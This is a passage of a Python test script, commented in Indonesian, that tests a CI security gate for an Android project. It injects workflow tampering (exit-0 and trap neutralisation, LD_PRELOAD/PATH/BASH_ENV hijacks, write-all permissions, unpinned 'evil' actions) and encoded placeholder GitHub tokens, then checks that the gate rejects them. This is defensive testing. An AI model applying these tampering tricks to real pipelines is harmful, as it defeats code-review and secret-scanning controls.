             ("  pull_request:\n",
              "  pull_request_target:\n")),
            ("wf3632kurangpath", "build-apk.yml",
             ("      - 'app/**'\n", ""))):
        klon3632 = klon(tmp, nama3632)
        p3632 = os.path.join(klon3632, ".github", "workflows",
                             berkas3632)
        with open(p3632, encoding="utf-8") as f:
            isi3632 = f.read()
        assert suntik3632[0] in isi3632, nama3632
        with open(p3632, "w", encoding="utf-8") as f:
            f.write(isi3632.replace(suntik3632[0],
                                    suntik3632[1], 1))
        git(klon3632, "add", "-A")
        git(klon3632, "commit", "-qm", "test: skenario 3632")
        rc3632, out3632 = jalan(klon3632, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("pemicu gerbang dimatikan " + nama3632
                + ": gerbang gagal (Audit 3632)",
                rc3632 != 0 and rc3632 != 124
                and "dinetralkan" in out3632)
        shutil.rmtree(klon3632, ignore_errors=True)

    # Audit 3633: isi blok run: penanda dipin templat
    # kanonis - penanda sebagai teks tak cukup.
    for nama3633, suntik3633 in (
            ("wf3633exit0sebelum",
             ("run: bash scripts/cek-cepat.sh",
              "run: |\n          exit 0\n"
              "          bash scripts/cek-cepat.sh")),
            ("wf3633exit0sebaris",
             ("run: bash scripts/cek-cepat.sh",
              "run: exit 0; bash scripts/cek-cepat.sh")),
            ("wf3633setplus",
             ("run: bash scripts/cek-cepat.sh",
              "run: |\n          set +eu\n"
              "          bash scripts/cek-cepat.sh")),
            ("wf3633heredoc",
             ("run: bash scripts/cek-cepat.sh",
              "run: |\n          cat <<'EOF'\n"
              "          bash scripts/cek-cepat.sh\n"
              "          EOF")),
            ("wf3633iffalse",
             ("run: bash scripts/cek-cepat.sh",
              "run: |\n          if false; then\n"
              "            bash scripts/cek-cepat.sh\n"
              "          fi")),
            ("wf3633fungsi",
             ("run: python3 tools/uji-verifikasi-1.py",
              "run: |\n          python3() { return 0; }\n"
              "          python3 tools/uji-verifikasi-1.py")),
            ("wf3633trap",
             ("run: bash scripts/cek-cepat.sh",
              "run: |\n          trap 'exit 0' ERR\n"
              "          bash scripts/cek-cepat.sh")),
            ("wf3633cd",
             ("run: bash scripts/cek-cepat.sh",
              "run: |\n          cd /tmp\n"
              "          bash scripts/cek-cepat.sh")),
            ("wf3633sambungan",
             ("run: bash scripts/cek-cepat.sh",
              "run: |\n          bash scripts/cek-cepat.sh \\\n"
              "            || true")),
            ("wf3633latar",
             ("run: bash scripts/cek-cepat.sh",
              "run: bash scripts/cek-cepat.sh & wait"))):
        klon3633 = klon(tmp, nama3633)
        p3633 = os.path.join(klon3633, ".github", "workflows",
                             "cek-wajib.yml")
        with open(p3633, encoding="utf-8") as f:
            isi3633 = f.read()
        assert suntik3633[0] in isi3633, nama3633
        with open(p3633, "w", encoding="utf-8") as f:
            f.write(isi3633.replace(suntik3633[0],
                                    suntik3633[1], 1))
        git(klon3633, "add", "-A")
        git(klon3633, "commit", "-qm", "test: skenario 3633")
        rc3633, out3633 = jalan(klon3633, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("run penanda bukan kanonis " + nama3633
                + ": gerbang gagal (Audit 3633)",
                rc3633 != 0 and rc3633 != 124
                and "dinetralkan" in out3633)
        shutil.rmtree(klon3633, ignore_errors=True)

    # Audit 3634: argumen penanda dipin templat
    # (Audit 3633) dan env allowlist - membelokkan
    # interpreter/rentang bentuk apa pun gagal.
    for nama3634, suntik3634 in (
            ("wf3634rentangtetap",
             ('python3 tools/verifikasi-patch.py --rentang "$RENTANG"',
              'python3 tools/verifikasi-patch.py --rentang "HEAD...HEAD"')),
            ("wf3634rentangkosong",
             ('RENTANG="${{ github.event.before }}...${{ github.sha }}"',
              'RENTANG=""')),
            ("wf3634pythonpath",
             ("run: python3 tools/uji-verifikasi-1.py",
              "run: PYTHONPATH=/tmp/evil python3 tools/uji-verifikasi-1.py")),
            ("wf3634path",
             ("run: bash scripts/cek-cepat.sh",
              "run: PATH=/tmp/evil:$PATH bash scripts/cek-cepat.sh")),
            ("wf3634ldpreload",
             ("run: bash scripts/cek-cepat.sh",
              "run: LD_PRELOAD=/tmp/evil.so bash scripts/cek-cepat.sh")),
            ("wf3634bashenv",
             ("run: bash scripts/cek-cepat.sh",
              "run: BASH_ENV=/tmp/evil.sh bash scripts/cek-cepat.sh")),
            ("wf3634argumen",
             ('python3 tools/verifikasi-patch.py --rentang "$RENTANG"',
              'python3 tools/verifikasi-patch.py --rentang "$RENTANG"'
              " --hanya-workflow")),
            ("wf3634envlangkah",
             ("run: bash scripts/cek-cepat.sh",
              "env:\n          PYTHONHOME: /tmp/evil\n"
              "        run: bash scripts/cek-cepat.sh")),
            ("wf3634envjob",
             ("    timeout-minutes: 75\n",
              "    timeout-minutes: 75\n    env:\n"
              "      IFS: x\n"))):
        klon3634 = klon(tmp, nama3634)
        p3634 = os.path.join(klon3634, ".github", "workflows",
                             "cek-wajib.yml")
        with open(p3634, encoding="utf-8") as f:
            isi3634 = f.read()
        assert suntik3634[0] in isi3634, nama3634
        with open(p3634, "w", encoding="utf-8") as f:
            f.write(isi3634.replace(suntik3634[0],
                                    suntik3634[1], 1))
        git(klon3634, "add", "-A")
        git(klon3634, "commit", "-qm", "test: skenario 3634")
        rc3634, out3634 = jalan(klon3634, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("argumen/env penanda dibelokkan " + nama3634
                + ": gerbang gagal (Audit 3634)",
                rc3634 != 0 and rc3634 != 124
                and "dinetralkan" in out3634)
        shutil.rmtree(klon3634, ignore_errors=True)

    # Audit 3635: struktur job gerbang dipin - langkah
    # sisipan dan checkout tak kanonis gagal.
    for nama3635, suntik3635 in (
            ("wf3635timpa",
             ("      - name: Verifikasi patch (tanpa SDK Android)\n",
              "      - run: echo x > tools/verifikasi-patch.py\n"
              "      - name: Verifikasi patch (tanpa SDK Android)\n")),
            ("wf3635actionlokal",
             ("      - name: Verifikasi patch (tanpa SDK Android)\n",
              "      - uses: ./.github/actions/evil\n"
              "      - name: Verifikasi patch (tanpa SDK Android)\n")),
            ("wf3635repo",
             ("          persist-credentials: false\n",
              "          persist-credentials: false\n"
              "          repository: orang/repo-lain\n")),
            ("wf3635refmundur",
             ("          persist-credentials: false\n",
              "          persist-credentials: false\n"
              "          ref: ${{ github.sha }}~1\n")),
            ("wf3635sparse",
             ("          persist-credentials: false\n",
              "          persist-credentials: false\n"
              "          sparse-checkout: README.md\n")),
            ("wf3635path",
             ("          persist-credentials: false\n",
              "          persist-credentials: false\n"
              "          path: subdir\n")),
            ("wf3635checkoutif",
             ("      - uses: actions/checkout@",
              "      - if: failure()\n"
              "        uses: actions/checkout@")),
            ("wf3635sisispan",
             ("      - name: Cek cepat (vektor 0.x, README, secret)\n",
              "      - run: echo sisipan\n"
              "      - name: Cek cepat (vektor 0.x, README, secret)\n")),
            ("wf3635tanpapersist",
             ("          persist-credentials: false\n", "")),
            ("wf3635gantinama",
             ("    name: Cek patch yang berubah\n",
              "    name: Cek ringan saja\n"))):
        klon3635 = klon(tmp, nama3635)
        p3635 = os.path.join(klon3635, ".github", "workflows",
                             "cek-wajib.yml")
        with open(p3635, encoding="utf-8") as f:
            isi3635 = f.read()
        kepala3635, sep3635, ekor3635 = isi3635.partition(
            "  verifikasi:\n")
        assert sep3635 and suntik3635[0] in ekor3635, nama3635
        with open(p3635, "w", encoding="utf-8") as f:
            f.write(kepala3635 + sep3635 + ekor3635.replace(
                suntik3635[0], suntik3635[1], 1))
        git(klon3635, "add", "-A")
        git(klon3635, "commit", "-qm", "test: skenario 3635")
        rc3635, out3635 = jalan(klon3635, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("struktur job gerbang dilanggar " + nama3635
                + ": gerbang gagal (Audit 3635)",
                rc3635 != 0 and rc3635 != 124
                and "dinetralkan" in out3635)
        shutil.rmtree(klon3635, ignore_errors=True)

    # Audit 3637: job build tak boleh memutasi SDK
    # sesudah gerbang; asersi aapt2 dipin keberadaannya.
    for nama3637, suntik3637 in (
            ("wf3637sed",
             ("      - name: Lint & unit test\n",
              "      - run: sed -i 's/targetSdk = 28/"
              "targetSdk = 34/' app/build.gradle.kts\n"
              "      - name: Lint & unit test\n")),
            ("wf3637initscript",
             ("./gradlew --no-daemon :app:lintDebug"
              " :app:testDebugUnitTest",
              "./gradlew --no-daemon --init-script"
              " evil.gradle.kts :app:lintDebug"
              " :app:testDebugUnitTest")),
            ("wf3637uses",
             ("      - name: Lint & unit test\n",
              "      - uses: contoh/jahat@"
              + "0" * 40 + "\n"
              "      - name: Lint & unit test\n")),
            ("wf3637tanpaassert",
             ('"$AAPT2" dump badging', '"$AAPT2" dump xmltree'))):
        klon3637 = klon(tmp, nama3637)
        p3637 = os.path.join(klon3637, ".github", "workflows",
                             "build-apk.yml")
        with open(p3637, encoding="utf-8") as f:
            isi3637 = f.read()
        assert suntik3637[0] in isi3637, nama3637
        with open(p3637, "w", encoding="utf-8") as f:
            f.write(isi3637.replace(suntik3637[0],
                                    suntik3637[1], 1))
        git(klon3637, "add", "-A")
        git(klon3637, "commit", "-qm", "test: skenario 3637")
        rc3637, out3637 = jalan(klon3637, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("mutasi SDK job build " + nama3637
                + ": gerbang gagal (Audit 3637)",
                rc3637 != 0 and rc3637 != 124
                and "Audit 3637" in out3637)
        shutil.rmtree(klon3637, ignore_errors=True)

    # Audit 3638: saring-push dipin utuh terhadap
    # daftar kanonis gerbang.
    for nama3638, suntik3638 in (
            ("wf3638lenganlebih",
             ("shim/*) DITANGGUNG=true ;;",
              "shim/*|SECURITY.md|docs/*) DITANGGUNG=true ;;")),
            ("wf3638lengan3",
             ("*) ;;", "*) DITANGGUNG=true ;;")),
            ("wf3638tukarbadan",
             ("CHANGELOG.md) ;;",
              "CHANGELOG.md) DITANGGUNG=true ;;")),
            ("wf3638lanjutfalse",
             ("LANJUT=true", "LANJUT=false")),
            ("wf3638echofalse",
             ('echo "lanjut=$LANJUT"',
              'echo "lanjut=false"')),
            ("wf3638kurangreadme",
             ("README.md|", ""))):
        klon3638 = klon(tmp, nama3638)
        p3638 = os.path.join(klon3638, ".github", "workflows",
                             "cek-wajib.yml")
        with open(p3638, encoding="utf-8") as f:
            isi3638 = f.read()
        assert suntik3638[0] in isi3638, nama3638
        with open(p3638, "w", encoding="utf-8") as f:
            f.write(isi3638.replace(suntik3638[0],
                                    suntik3638[1], 1))
        git(klon3638, "add", "-A")
        git(klon3638, "commit", "-qm", "test: skenario 3638")
        rc3638, out3638 = jalan(klon3638, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("saring-push dilanggar " + nama3638
                + ": gerbang gagal (Audit 3638)",
                rc3638 != 0 and rc3638 != 124
                and "dinetralkan" in out3638)
        shutil.rmtree(klon3638, ignore_errors=True)

    # Audit 3684: sisa kelas netralisasi job penanda/
    # needs - concurrency workflow tanpa syarat,
    # saring-push timeout/runs-on tak kanonis, dan
    # needs matrix-kosong/environment (job tak pernah
    # dibuat/menunggu approval, check ter-skip).
    for nama3684, berkas3684, suntik3684 in (
            ("wf3684conc", "cek-wajib.yml",
             ("  cancel-in-progress: ${{ github.event_name"
              " == 'pull_request' }}",
              "  cancel-in-progress: true")),
            ("wf3684saringtimeout", "cek-wajib.yml",
             ("    timeout-minutes: 5\n    outputs:",
              "    timeout-minutes: 1\n    outputs:")),
            ("wf3684saringruns", "cek-wajib.yml",
             ("    if: github.event_name == 'push'\n"
              "    runs-on: ubuntu-24.04",
              "    if: github.event_name == 'push'\n"
              "    runs-on: ubuntu-0.0")),
            ("wf3684needsmatrix", "build-apk.yml",
             ("    name: Cek patch yang berubah (build-apk)\n"
              "    runs-on: ubuntu-24.04",
              "    name: Cek patch yang berubah (build-apk)\n"
              "    needs: penghalang3684\n"
              "    runs-on: ubuntu-24.04")),
            ("wf3684needsenv", "build-apk.yml",
             ("    name: Cek patch yang berubah (build-apk)\n"
              "    runs-on: ubuntu-24.04",
              "    name: Cek patch yang berubah (build-apk)\n"
              "    needs: penghalang3684\n"
              "    runs-on: ubuntu-24.04"))):
        klon3684 = klon(tmp, nama3684)
        p3684 = os.path.join(klon3684, ".github", "workflows",
                             berkas3684)
        with open(p3684, encoding="utf-8") as f:
            isi3684 = f.read()
        assert suntik3684[0] in isi3684, nama3684
        isi3684 = isi3684.replace(suntik3684[0],
                                  suntik3684[1], 1)
        if nama3684 == "wf3684needsmatrix":
            isi3684 += ("\n  penghalang3684:\n"
                        "    runs-on: ubuntu-24.04\n"
                        "    strategy:\n"
                        "      matrix:\n"
                        "        x: []\n"
                        "    steps:\n"
                        "      - run: echo x\n")
        elif nama3684 == "wf3684needsenv":
            isi3684 += ("\n  penghalang3684:\n"
                        "    runs-on: ubuntu-24.04\n"
                        "    environment: prod\n"
                        "    steps:\n"
                        "      - run: echo x\n")
        with open(p3684, "w", encoding="utf-8") as f:
            f.write(isi3684)
        git(klon3684, "add", "-A")
        git(klon3684, "commit", "-qm", "test: skenario 3684")
        rc3684, out3684 = jalan(klon3684, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("netralisasi job/needs " + nama3684
                + ": gerbang gagal (Audit 3684)",
                rc3684 != 0 and rc3684 != 124
                and "dinetralkan" in out3684)
        shutil.rmtree(klon3684, ignore_errors=True)

    # Audit 3685: env berbahaya nama apa pun di
    # langkah/job/workflow penanda wajib gagal oleh
    # allowlist Audit 3634, bukan denylist nama -
    # termasuk nama yang dulu lolos (IFS, PYTHONHOME,
    # LD_LIBRARY_PATH, GIT_DIR, CDPATH, kawan-kawan).
    for nama3685, suntik3685 in tuple(
            ("wf3685langkah" + e3685.lower().replace("_", ""),
             ("run: bash scripts/cek-cepat.sh",
              "env:\n          " + e3685 + ": /tmp/evil\n"
              "        run: bash scripts/cek-cepat.sh"))
            for e3685 in ("IFS", "PYTHONHOME",
                          "PYTHONSTARTUP",
                          "LD_LIBRARY_PATH",
                          "DYLD_LIBRARY_PATH", "GIT_DIR",
                          "GIT_WORK_TREE", "BASHOPTS",
                          "CDPATH")) + (
            ("wf3685workflow",
             ("permissions:\n  contents: read\n",
              "permissions:\n  contents: read\n"
              "env:\n  LD_LIBRARY_PATH: /tmp/evil\n")),
            ("wf3685job",
             ("    timeout-minutes: 75\n",
              "    timeout-minutes: 75\n    env:\n"
              "      GIT_DIR: /tmp/evil\n"))):
        klon3685 = klon(tmp, nama3685)
        p3685 = os.path.join(klon3685, ".github", "workflows",
                             "cek-wajib.yml")
        with open(p3685, encoding="utf-8") as f:
            isi3685 = f.read()
        assert suntik3685[0] in isi3685, nama3685
        with open(p3685, "w", encoding="utf-8") as f:
            f.write(isi3685.replace(suntik3685[0],
                                    suntik3685[1], 1))
        git(klon3685, "add", "-A")
        git(klon3685, "commit", "-qm", "test: skenario 3685")
        rc3685, out3685 = jalan(klon3685, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("env berbahaya penanda " + nama3685
                + ": gerbang gagal (Audit 3685)",
                rc3685 != 0 and rc3685 != 124
                and "dinetralkan" in out3685)
        shutil.rmtree(klon3685, ignore_errors=True)

    # Audit 3686: workflow bukan pemilik penanda pun
    # tak bebas dinetralkan - if:false, uses tak
    # terpin, permissions write-all, dan coe di
    # gitleaks/codeql/stale wajib gagal.
    for nama3686, berkas3686, suntik3686 in (
            ("wf3686iffalse", "gitleaks.yml",
             ("      - name: Gitleaks scan\n",
              "      - name: Gitleaks scan\n"
              "        if: false\n")),
            ("wf3686uses", "gitleaks.yml",
             ("uses: gitleaks/gitleaks-action@"
              "e0c47f4f8be36e29cdc102c57e68cb5cbf0e8d1e",
              "uses: gitleaks/gitleaks-action@main")),
            ("wf3686writeall", "gitleaks.yml",
             ("permissions:\n  contents: read\n",
              "permissions: write-all\n")),
            ("wf3686jobwriteall", "codeql.yml",
             ("    permissions:\n"
              "      actions: read\n"
              "      contents: read\n"
              "      security-events: write\n",
              "    permissions: write-all\n")),
            ("wf3686coe", "stale.yml",
             ("    timeout-minutes: 15\n",
              "    timeout-minutes: 15\n"
              "    continue-on-error: true\n"))):
        klon3686 = klon(tmp, nama3686)
        p3686 = os.path.join(klon3686, ".github", "workflows",
                             berkas3686)
        with open(p3686, encoding="utf-8") as f:
            isi3686 = f.read()
        assert suntik3686[0] in isi3686, nama3686
        with open(p3686, "w", encoding="utf-8") as f:
            f.write(isi3686.replace(suntik3686[0],
                                    suntik3686[1], 1))
        git(klon3686, "add", "-A")
        git(klon3686, "commit", "-qm", "test: skenario 3686")
        rc3686, out3686 = jalan(klon3686, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("workflow non-penanda dinetralkan "
                + nama3686 + ": gerbang gagal (Audit 3686)",
                rc3686 != 0 and rc3686 != 124
                and "Audit 3686" in out3686)
        shutil.rmtree(klon3686, ignore_errors=True)

    # Audit 3687: ejaan setter/properti *SdkVersion
    # dan refleksi nama SDK wajib terbaca gerbang -
    # dulu nilai terbaca tetap 28.
    for nama3687, suntik3687, frasa3687 in (
            ("sdk3687setterversion",
             "targetSdk = 28\n        setTargetSdkVersion(34)",
             "targetSdk 34 >= 29"),
            ("sdk3687propversion",
             "targetSdk = 28\n        targetSdkVersion = 34",
             "targetSdk 34 >= 29"),
            ("sdk3687afterevaluate",
             "targetSdk = 28\n        afterEvaluate {"
             " setTargetSdkVersion(34) }",
             "targetSdk 34 >= 29"),
            ("sdk3687minversion",
             "minSdk = 21\n        minSdkVersion = 19",
             "minSdk 19 != 21"),
            ("sdk3687refleksi",
             "targetSdk = 28\n        javaClass.getMethod("
             "\"setTargetSdkVersion\")",
             "targetSdk bukan literal")):
        klon3687 = klon(tmp, nama3687)
        p3687 = os.path.join(klon3687, "app",
                             "build.gradle.kts")
        with open(p3687, encoding="utf-8") as f:
            isi3687 = f.read()
        asal3687 = suntik3687.split("\n")[0].strip()
        assert asal3687 in isi3687, nama3687
        with open(p3687, "w", encoding="utf-8") as f:
            f.write(isi3687.replace(asal3687,
                                    suntik3687.strip(), 1))
        with open(os.path.join(klon3687, "CHANGELOG.md"), "a",
                  encoding="utf-8") as f:
            f.write("\n<!-- skenario 3687 -->\n")
        git(klon3687, "add", "-A")
        git(klon3687, "commit", "-qm", "test: skenario 3687")
        rc3687, out3687 = jalan(klon3687, [sys.executable, GERBANG,
                                           "--rentang",
                                           "HEAD~1..HEAD"])
        periksa("penugasan SDK ejaan lain " + nama3687
                + ": gerbang gagal (Audit 3687)",
                rc3687 != 0 and rc3687 != 124
                and frasa3687 in out3687)
        shutil.rmtree(klon3687, ignore_errors=True)

    # Audit 3688: hapus path dari daftar paths push
    # DAN lengan case saring-push sekaligus wajib
    # gagal oleh daftar kanonis PATHS_WAJIB gerbang,
    # walau kedua salinan workflow tetap identik.
    for nama3688, path3688 in (
            ("wf3688readme", "README.md"),
            ("wf3688changelog", "CHANGELOG.md")):
        klon3688 = klon(tmp, nama3688)
        p3688 = os.path.join(klon3688, ".github", "workflows",
                             "cek-wajib.yml")
        with open(p3688, encoding="utf-8") as f:
            isi3688 = f.read()
        jarum_paths3688 = "      - '" + path3688 + "'\n"
        jarum_case3688 = path3688 + "|"
        if jarum_case3688 not in isi3688:
            jarum_case3688 = "|" + path3688
        assert jarum_paths3688 in isi3688, nama3688
        assert jarum_case3688 in isi3688, nama3688
        isi3688 = isi3688.replace(jarum_paths3688, "", 1)
        isi3688 = isi3688.replace(jarum_case3688, "", 1)
        with open(p3688, "w", encoding="utf-8") as f:
            f.write(isi3688)
        git(klon3688, "add", "-A")
        git(klon3688, "commit", "-qm", "test: skenario 3688")
        rc3688, out3688 = jalan(klon3688, [sys.executable, GERBANG,
                                           "--hanya-workflow"])
        periksa("path kanonis dihapus dua daftar "
                + nama3688 + ": gerbang gagal (Audit 3688)",
                rc3688 != 0 and rc3688 != 124
                and "dinetralkan" in out3688)
        shutil.rmtree(klon3688, ignore_errors=True)

    # Audit 3689: token sebagai nama author/committer
    # commit perantara wajib tertangkap pindai secret,
    # walau pesan dan berkas bersih.
    token3689 = "gh" + "p_" + "A" * 36
    for nama3689 in ("author", "committer"):
        klon3689 = klon(tmp, "secret3689" + nama3689)
        with open(os.path.join(klon3689, "CHANGELOG.md"), "a",
                  encoding="utf-8") as f:
            f.write("\n<!-- skenario 3689 -->\n")
        git(klon3689, "add", "-A")
        if nama3689 == "author":
            git(klon3689, "commit", "-qm",
                "fix: skenario 3689",
                "--author=" + token3689 + " <uji@lokal>")
        else:
            git(klon3689, "-c", "user.name=" + token3689,
                "commit", "-qm", "fix: skenario 3689")
        with open(os.path.join(klon3689, "CHANGELOG.md"), "a",
                  encoding="utf-8") as f:
            f.write("\n<!-- skenario 3689 bersih -->\n")
        git(klon3689, "add", "-A")
        git(klon3689, "commit", "-qm",
            "fix: skenario 3689 bersih")
        rc3689, out3689 = jalan(klon3689, [sys.executable, GERBANG,
                                           "--rentang",
                                           "HEAD~2..HEAD"])
        periksa("secret metadata commit " + nama3689
                + ": gerbang gagal (Audit 3689)",
                rc3689 != 0 and rc3689 != 124
                and "Secret pada commit perantara" in out3689)
        shutil.rmtree(klon3689, ignore_errors=True)

    # Audit 3690: wadah/encoding secret perantara -
    # UTF-32LE/BE, sisipan titik, gzip, base64, dan
    # terbelah dua berkas wajib tertangkap; wadah jinak
    # yang sama bentuknya wajib lolos (kontrol).
    import base64 as _b64_3690
    import gzip as _gz_3690
    token3690 = "gh" + "p_" + "A" * 36
    wadah3690 = (
        ("utf32le", token3690.encode("utf-32-le")),
        ("utf32be", token3690.encode("utf-32-be")),
        ("titik", ".".join(token3690).encode()),
        ("gzip", _gz_3690.compress(token3690.encode())),
        ("base64", _b64_3690.b64encode(
            token3690.encode())),
        ("b64gzip", _b64_3690.b64encode(
            _gz_3690.compress(token3690.encode()))),
    )
    for nama3690, isi3690 in wadah3690:
        klon3690 = klon(tmp, "secret3690" + nama3690)
        with open(os.path.join(klon3690, "wadah3690.txt"),
                  "wb") as f:
            f.write(isi3690 + b"\n")
        git(klon3690, "add", "-A")
        git(klon3690, "commit", "-qm", "fix: skenario 3690")
        with open(os.path.join(klon3690, "wadah3690.txt"),
                  "w", encoding="utf-8") as f:
            f.write("bersih\n")
        git(klon3690, "add", "-A")
        git(klon3690, "commit", "-qm",
            "fix: skenario 3690 bersih")
        rc3690, out3690 = jalan(
            klon3690, [sys.executable, GERBANG,
                       "--rentang", "HEAD~2..HEAD"])
        periksa("secret wadah " + nama3690
                + ": gerbang gagal (Audit 3690)",
                rc3690 != 0 and rc3690 != 124
                and "Secret pada commit perantara" in out3690,
                "" if "Secret pada commit perantara"
                in out3690 else out3690[-400:])
        shutil.rmtree(klon3690, ignore_errors=True)
    klon3690 = klon(tmp, "secret3690belah")
    with open(os.path.join(klon3690, "belah3690a.txt"),
              "w", encoding="utf-8") as f:
        f.write(token3690[:20])
    with open(os.path.join(klon3690, "belah3690b.txt"),
              "w", encoding="utf-8") as f:
        f.write(token3690[20:] + "\n")
    git(klon3690, "add", "-A")
    git(klon3690, "commit", "-qm", "fix: skenario 3690 belah")
    for nama3690 in ("belah3690a.txt", "belah3690b.txt"):
        with open(os.path.join(klon3690, nama3690),
                  "w", encoding="utf-8") as f:
            f.write("bersih\n")
    git(klon3690, "add", "-A")
    git(klon3690, "commit", "-qm",
        "fix: skenario 3690 belah bersih")
    rc3690, out3690 = jalan(
        klon3690, [sys.executable, GERBANG,
                   "--rentang", "HEAD~2..HEAD"])
    periksa("secret terbelah dua berkas: gerbang gagal "
            "(Audit 3690)",
            rc3690 != 0 and rc3690 != 124
            and "Secret pada commit perantara" in out3690,
            "" if "Secret pada commit perantara" in out3690
            else out3690[-400:])
    shutil.rmtree(klon3690, ignore_errors=True)
    klon3690 = klon(tmp, "secret3690jinak")
    jinak3690 = b"halo dunia ini teks jinak biasa saja"
    # Bentuk biner jinak (utf32/gzip mentah) memang
    # ditolak aturan berkas biner tak dikenal, jadi
    # kontrolnya bentuk teks: base64 dari utf32/gzip
    # jinak + base64/titik jinak.
    with open(os.path.join(klon3690, "wadah3690.txt"),
              "wb") as f:
        f.write(_b64_3690.b64encode(
            jinak3690.decode().encode("utf-32-le")))
        f.write(b"\n")
        f.write(_b64_3690.b64encode(
            _gz_3690.compress(jinak3690)))
        f.write(b"\n")
        f.write(_b64_3690.b64encode(jinak3690))
        f.write(b"\n")
        f.write(".".join("teksjinakbiasa").encode())
        f.write(b"\n")
    with open(os.path.join(klon3690, "belah3690a.txt"),
              "w", encoding="utf-8") as f:
        f.write("paruh jinak pertama")
    with open(os.path.join(klon3690, "belah3690b.txt"),
              "w", encoding="utf-8") as f:
        f.write("paruh jinak kedua\n")
    git(klon3690, "add", "-A")
    git(klon3690, "commit", "-qm", "fix: skenario 3690 jinak")
    rc3690, out3690 = jalan(
        klon3690, [sys.executable, GERBANG,
                   "--rentang", "HEAD~1..HEAD"])
    periksa("wadah jinak b64-utf32/b64-gzip/base64/titik/belah: "
            "gerbang lolos (Audit 3690)",
            rc3690 == 0,
            "" if rc3690 == 0 else out3690[-400:])
    shutil.rmtree(klon3690, ignore_errors=True)

    # Audit 3694: operand "-" sesudah/sebelum berkas
    # tetap stdin bagi multi-operand + keluarga
    # skrip; kontrol operand tunggal/keluaran.
    skenario_substitusi(tmp, 'sub369401',
                        '> >(cat berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'cat berkas.txt -: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369402',
                        '> >(cat - berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'cat - berkas.txt: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369403',
                        '> >(grep pola berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'grep pola berkas.txt -: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369404',
                        '> >(grep pola - berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'grep pola - berkas.txt: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369405',
                        '> >(sed -n p berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'sed -n p berkas.txt -: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369406',
                        '> >(awk \'{print}\' berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'awk berkas.txt -: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369407',
                        '> >(jq . berkas.json -; cat >> "$GITHUB_OUTPUT")',
                        'jq . berkas.json -: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369408',
                        '> >(head berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'head berkas.txt -: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369409',
                        '> >(wc berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'wc berkas.txt -: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369410',
                        '> >(sort berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'sort berkas.txt -: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369411',
                        '> >(md5sum berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'md5sum berkas.txt -: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369412',
                        '> >(less berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'less berkas.txt -: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369413',
                        '> >(pager berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'pager berkas.txt -: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369414',
                        '> >(cat /dev/stdin berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'cat /dev/stdin berkas.txt: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369415',
                        '> >(grep pola /dev/stdin berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'grep pola /dev/stdin berkas.txt: gerbang gagal (Audit 3694)', False)

    skenario_substitusi(tmp, 'sub369416',
                        '> >(cat berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'cat berkas.txt: gerbang lolos (Audit 3694)', True)

    skenario_substitusi(tmp, 'sub369417',
                        '> >(grep pola berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'grep pola berkas.txt: gerbang lolos (Audit 3694)', True)

    skenario_substitusi(tmp, 'sub369418',
                        '> >(uniq berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'uniq berkas.txt -: gerbang lolos (Audit 3694)', True)

    skenario_substitusi(tmp, 'sub369419',
                        '> >(shuf berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'shuf berkas.txt -: gerbang lolos (Audit 3694)', True)

    skenario_substitusi(tmp, 'sub369420',
                        '> >(base64 berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'base64 berkas.txt -: gerbang lolos (Audit 3694)', True)

    skenario_substitusi(tmp, 'sub369421',
                        '> >(strings berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'strings berkas.txt -: gerbang lolos (Audit 3694)', True)

    skenario_substitusi(tmp, 'sub369422',
                        '> >(split berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'split berkas.txt -: gerbang lolos (Audit 3694)', True)

    skenario_substitusi(tmp, 'sub369423',
                        '> >(logger pesan -; cat >> "$GITHUB_OUTPUT")',
                        'logger pesan -: gerbang lolos (Audit 3694)', True)

    skenario_substitusi(tmp, 'sub369424',
                        '> >(sed -i s/a/b/ berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'sed -i s/a/b/ berkas.txt -: gerbang lolos (Audit 3694)', True)

    # Audit 3695: col/m4/at/batch/age penguras
